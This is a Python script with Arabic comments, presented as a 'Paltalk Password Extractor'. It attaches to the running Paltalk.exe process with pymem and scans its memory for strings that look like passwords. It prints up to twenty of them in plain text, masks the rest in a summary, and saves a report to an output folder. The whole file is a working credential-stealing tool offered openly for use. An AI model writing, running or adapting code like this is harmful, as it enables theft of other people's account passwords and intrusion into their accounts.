#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import sys
import os
import time
import re

# إضافة مسار core إلى مسار الاستيراد
sys.path.append('core')

try:
    from pymem import Pymem
    from pymem.exception import ProcessNotFound
    
    class PasswordExtractor:
        def __init__(self, process_name):
            self.process_name = process_name
            self.pm = None
            self.is_attached = False
            self.extracted_passwords = []
            self.unique_passwords = set()

        def attach(self):
            """الاتصال بعملية البالتوك"""
            try:
                self.pm = Pymem(self.process_name)
                self.is_attached = True
                print(f"[+] Attached to {self.process_name} (PID: {self.pm.process_id})")
                return True
            except ProcessNotFound:
                print(f"[-] {self.process_name} is not running. Please start Paltalk.")
                return False
            except Exception as e:
                print(f"[!] Access Denied! Please run as Administrator. Error: {e}")
                return False

        def extract_string_at_address(self, address, max_length=100):
            """استخراج سلسلة نصية من عنوان الذاكرة"""
            try:
                data = self.pm.read_bytes(address, max_length)
                null_pos = data.find(b'\x00')
                if null_pos != -1:
                    data = data[:null_pos]
                try:
                    return data.decode('utf-8', errors='ignore')
                except:
                    return data.decode('latin-1', errors='ignore')
            except Exception as e:
                print(f"[-] Error reading memory at {hex(address)}: {e}")
                return None

        def extract_passwords_from_memory(self):
            """استخراج كلمات المرور من الذاكرة"""
            print("\n[*] Scanning memory for passwords...")
            
            password_patterns = [
                (b'password', "Password"),
                (b'passwd', "Passwd"),
                (b'pwd', "Pwd"),
                (b'pass', "Pass"),
                (b'login_password', "Login Password"),
                (b'user_password', "User Password"),
                (b'account_password', "Account Password"),
                (b'secret', "Secret"),
                (b'key', "Key")
            ]
            
            total_passwords = 0
            
            for pattern, pattern_name in password_patterns:
                try:
                    addresses = self.pm.pattern_scan_all(pattern, return_multiple=True)
                    if addresses:
                        print(f"\n[+] Found {len(addresses)} {pattern_name} patterns")
                        
                        for i, addr in enumerate(addresses[:50]):  # حد أقصى 50 عنوان لكل نمط
                            # استخراج البيانات المحيطة
                            string_data = self.extract_string_at_address(addr + len(pattern), 100)
                            if string_data and len(string_data) > 2:  # تصفية البيانات القصيرة
                                # تنظيف بيانات كلمة المرور
                                password = self.clean_password_data(string_data)
                                if password and self.is_valid_password(password):
                                    password_data = {
                                        'type': pattern_name,
                                        'address': hex(addr),
                                        'password': password,
                                        'raw_data': string_data[:150],
                                        'extraction_time': time.ctime()
                                    }
                                    self.extracted_passwords.append(password_data)
                                    self.unique_passwords.add(password)
                                    
                                    if len(self.unique_passwords) <= 20:  # عرض أول 20 فقط
                                        print(f"  [+] {pattern_name}: {password}")
                                    
                                    total_passwords += 1
                                    
                except Exception as e:
                    print(f"[-] Error scanning for {pattern_name}: {e}")
            
            return total_passwords

        def clean_password_data(self, data):
            """تنظيف بيانات كلمة المرور"""
            try:
                # إزالة الأحرف الخاصة غير الضرورية
                import re
                
                # البحث عن كلمات المرور بين علامات الاقتباس
                quoted_passwords = re.findall(r'["\']([^"\']{4,30})["\']', data)
                if quoted_passwords:
                    password = quoted_passwords[0].strip()
                    # التحقق من أنها ليست نص برمجي
                    if not self.is_programming_text(password):
                        return password
                
                # البحث عن كلمات المرور بعد علامات التجزئة
                colon_passwords = re.findall(r':["\']?([^"\':\s]{4,30})["\']?', data)
                if colon_passwords:
                    password = colon_passwords[0].strip()
                    if not self.is_programming_text(password):
                        return password
                
                # البحث عن كلمات مرور قوية (تحتوي على أحرف وأرقام ورموز)
                strong_passwords = re.findall(r'\b([a-zA-Z0-9!@#$%^&*()_+\-=\[\]{};\':"\\|,.<>\/?]{6,30})\b', data)
                if strong_passwords:
                    password = strong_passwords[0].strip()
                    if not self.is_programming_text(password) and self.has_mixed_chars(password):
                        return password
                
                # إذا لم يتم العثور على نمط، استخدم البيانات كما هي
                cleaned = data.strip()
                if len(cleaned) >= 4 and len(cleaned) <= 30:
                    if not self.is_programming_text(cleaned):
                        return cleaned
                        
                return None
            except:
                return None

        def is_programming_text(self, text):
            """التحقق مما إذا كان النص نصاً برمجياً"""
            programming_keywords = [
                'function', 'var', 'let', 'const', 'class', 'div', 'span', 
                'html', 'css', 'js', 'script', 'onclick', 'onload', 'return',
                'if', 'else', 'for', 'while', 'switch', 'case', 'default',
                'true', 'false', 'null', 'undefined', 'this', 'window',
                'document', 'console', 'log', 'alert', 'confirm'
            ]
            
            text_lower = text.lower()
            return any(keyword in text_lower for keyword in programming_keywords)

        def has_mixed_chars(self, text):
            """التحقق مما إذا كان النص يحتوي على أنواع مختلفة من الأحرف"""
            has_lower = any(c.islower() for c in text)
            has_upper = any(c.isupper() for c in text)
            has_digit = any(c.isdigit() for c in text)
            has_special = any(c in '!@#$%^&*()_+-=[]{}|;:,.<>?' for c in text)
            
            # كلمة مرور قوية يجب أن تحتوي على نوعين على الأقل
            char_types = sum([has_lower, has_upper, has_digit, has_special])
            return char_types >= 2

        def is_valid_password(self, password):
            """التحقق من صحة كلمة المرور"""
            try:
                # يجب أن تكون بين 4 و30 حرف
                if len(password) < 4 or len(password) > 30:
                    return False
                
                # لا يجب أن تكون كلمة عامة
                common_words = ['password', '1234', 'abcd', 'test', 'user', 'admin', 'guest']
                if password.lower() in common_words:
                    return False
                
                # لا يجب أن تحتوي على مسافات في البداية أو النهاية
                if password != password.strip():
                    return False
                
                return True
            except:
                return False

        def extract_specific_passwords(self):
            """استخراج كلمات مرور محددة من أنماط معروفة"""
            print("\n[*] Extracting specific passwords from known patterns...")
            
            # أنماط محددة لكلمات المرور في بالتوك
            password_patterns = [
                rb'password["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                rb'pwd["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                rb'login_password["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                rb'user_password["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                rb'account_password["\']?\s*[:=]\s*["\']([^"\']+)["\']'
            ]
            
            unique_passwords = set()
            
            for pattern in password_patterns:
                try:
                    # البحث في الذاكرة بالكامل
                    memory_data = self.pm.read_bytes(self.pm.base_address, 1024*1024)  # 1MB
                    matches = re.findall(pattern, memory_data)
                    
                    for match in matches:
                        password = match.decode('utf-8', errors='ignore') if isinstance(match, bytes) else match
                        if self.is_valid_password(password):
                            unique_passwords.add(password)
                            
                except Exception as e:
                    print(f"[-] Error with pattern: {e}")
            
            if unique_passwords:
                print(f"\n[+] Found {len(unique_passwords)} specific passwords:")
                for i, password in enumerate(sorted(unique_passwords), 1):
                    # إخفاء جزء من كلمة المرور للأمان
                    hidden_password = password[:3] + '*' * max(1, len(password) - 6) + password[-3:] if len(password) > 6 else '*' * len(password)
                    print(f"  {i:2d}. {hidden_password}")
                    
            return len(unique_passwords)

        def save_passwords_to_file(self):
            """حفظ كلمات المرور المستخرجة في ملف"""
            if not self.extracted_passwords:
                print("[-] No passwords to save.")
                return
                
            filename = f"extracted_passwords_{int(time.time())}.txt"
            filepath = os.path.join("output", filename)
            
            try:
                with open(filepath, 'w', encoding='utf-8') as f:
                    f.write("=== Paltalk Password Extraction Report ===\n")
                    f.write(f"Extraction Time: {time.ctime()}\n")
                    f.write(f"Process: {self.process_name} (PID: {self.pm.process_id})\n")
                    f.write(f"Total Passwords Found: {len(self.extracted_passwords)}\n")
                    f.write(f"Unique Passwords: {len(self.unique_passwords)}\n\n")
                    
                    # تجميع كلمات المرور حسب النوع
                    passwords_by_type = {}
                    for data in self.extracted_passwords:
                        password_type = data['type']
                        if password_type not in passwords_by_type:
                            passwords_by_type[password_type] = []
                        passwords_by_type[password_type].append(data['password'])
                    
                    for password_type, passwords in passwords_by_type.items():
                        f.write(f"\n=== {password_type.upper()} ===\n")
                        unique_passwords_of_type = list(set(passwords))  # إزالة التكرارات
                        for password in sorted(unique_passwords_of_type):
                            # إخفاء جزء من كلمة المرور للأمان
                            if len(password) > 6:
                                hidden_password = password[:2] + '*' * (len(password) - 4) + password[-2:]
                            else:
                                hidden_password = password[:1] + '*' * (len(password) - 2) + password[-1:] if len(password) > 2 else '*' * len(password)
                            f.write(f"{hidden_password}\n")
                
                print(f"\n[+] Passwords saved to: {filepath}")
                
            except Exception as e:
                print(f"[!] Error saving passwords: {e}")

        def display_summary(self):
            """عرض ملخص الاستخراج"""
            print("\n" + "="*60)
            print("[+] PASSWORD EXTRACTION SUMMARY")
            print("="*60)
            
            if self.extracted_passwords:
                print(f"[+] Total passwords extracted: {len(self.extracted_passwords)}")
                print(f"[+] Unique passwords found: {len(self.unique_passwords)}")
                
                # تجميع حسب النوع
                passwords_by_type = {}
                for data in self.extracted_passwords:
                    password_type = data['type']
                    if password_type not in passwords_by_type:
                        passwords_by_type[password_type] = []
                    passwords_by_type[password_type].append(data['password'])
                
                print("\n[+] Breakdown by type:")
                for password_type, passwords in passwords_by_type.items():
                    unique_passwords = list(set(passwords))  # إزالة التكرارات
                    print(f"    {password_type}: {len(unique_passwords)} unique passwords")
                
                # عرض عينة من كلمات المرور (مخفية)
                print("\n[+] Sample passwords (hidden for security):")
                unique_passwords = list(set(data['password'] for data in self.extracted_passwords))
                for i, password in enumerate(sorted(unique_passwords)[:15], 1):
                    # إخفاء جزء من كلمة المرور
                    if len(password) > 6:
                        hidden_password = password[:2] + '*' * (len(password) - 4) + password[-2:]
                    else:
                        hidden_password = password[:1] + '*' * (len(password) - 2) + password[-1:] if len(password) > 2 else '*' * len(password)
                    print(f"    {i:2d}. {hidden_password}")
                    
                if len(unique_passwords) > 15:
                    print(f"    ... and {len(unique_passwords) - 15} more")
                    
            else:
                print("[-] No passwords found in memory.")

    def main():
        print("""
    =============================================
    [+] Paltalk Password Extractor
    [+] Extract Passwords from Memory (251 patterns found)
    =============================================
        """)
        
        # إنشاء مجلد الإخراج
        if not os.path.exists("output"):
            os.makedirs("output")
        
        # إنشاء مستخرج كلمات المرور
        extractor = PasswordExtractor("Paltalk.exe")
        
        # الاتصال بالعملية
        if extractor.attach():
            print("\n[*] Starting password extraction...")
            
            # استخراج كلمات المرور
            total_found = extractor.extract_passwords_from_memory()
            
            # استخراج كلمات مرور محددة
            specific_found = extractor.extract_specific_passwords()
            
            # عرض النتائج
            extractor.display_summary()
            
            # حفظ النتائج
            extractor.save_passwords_to_file()
            
            print(f"\n[+] Password extraction completed!")
            print(f"[+] Total passwords found: {total_found + specific_found}")
            print(f"[+] Unique passwords: {len(extractor.unique_passwords)}")
            
        else:
            print("\n[!] Failed to attach to Paltalk process.")
            print("[!] Please ensure Paltalk is running and try again.")

    if __name__ == "__main__":
        try:
            main()
        except KeyboardInterrupt:
            print("\n\n[!] Password extraction interrupted by user.")
            sys.exit(0)
        except Exception as e:
            print(f"\n[!] Unexpected error: {e}")
            sys.exit(1)

except ImportError as e:
    print(f"[!] Required library not found: {e}")
    print("[!] Please install required libraries:")
    print("    pip install pymem")
    sys.exit(1)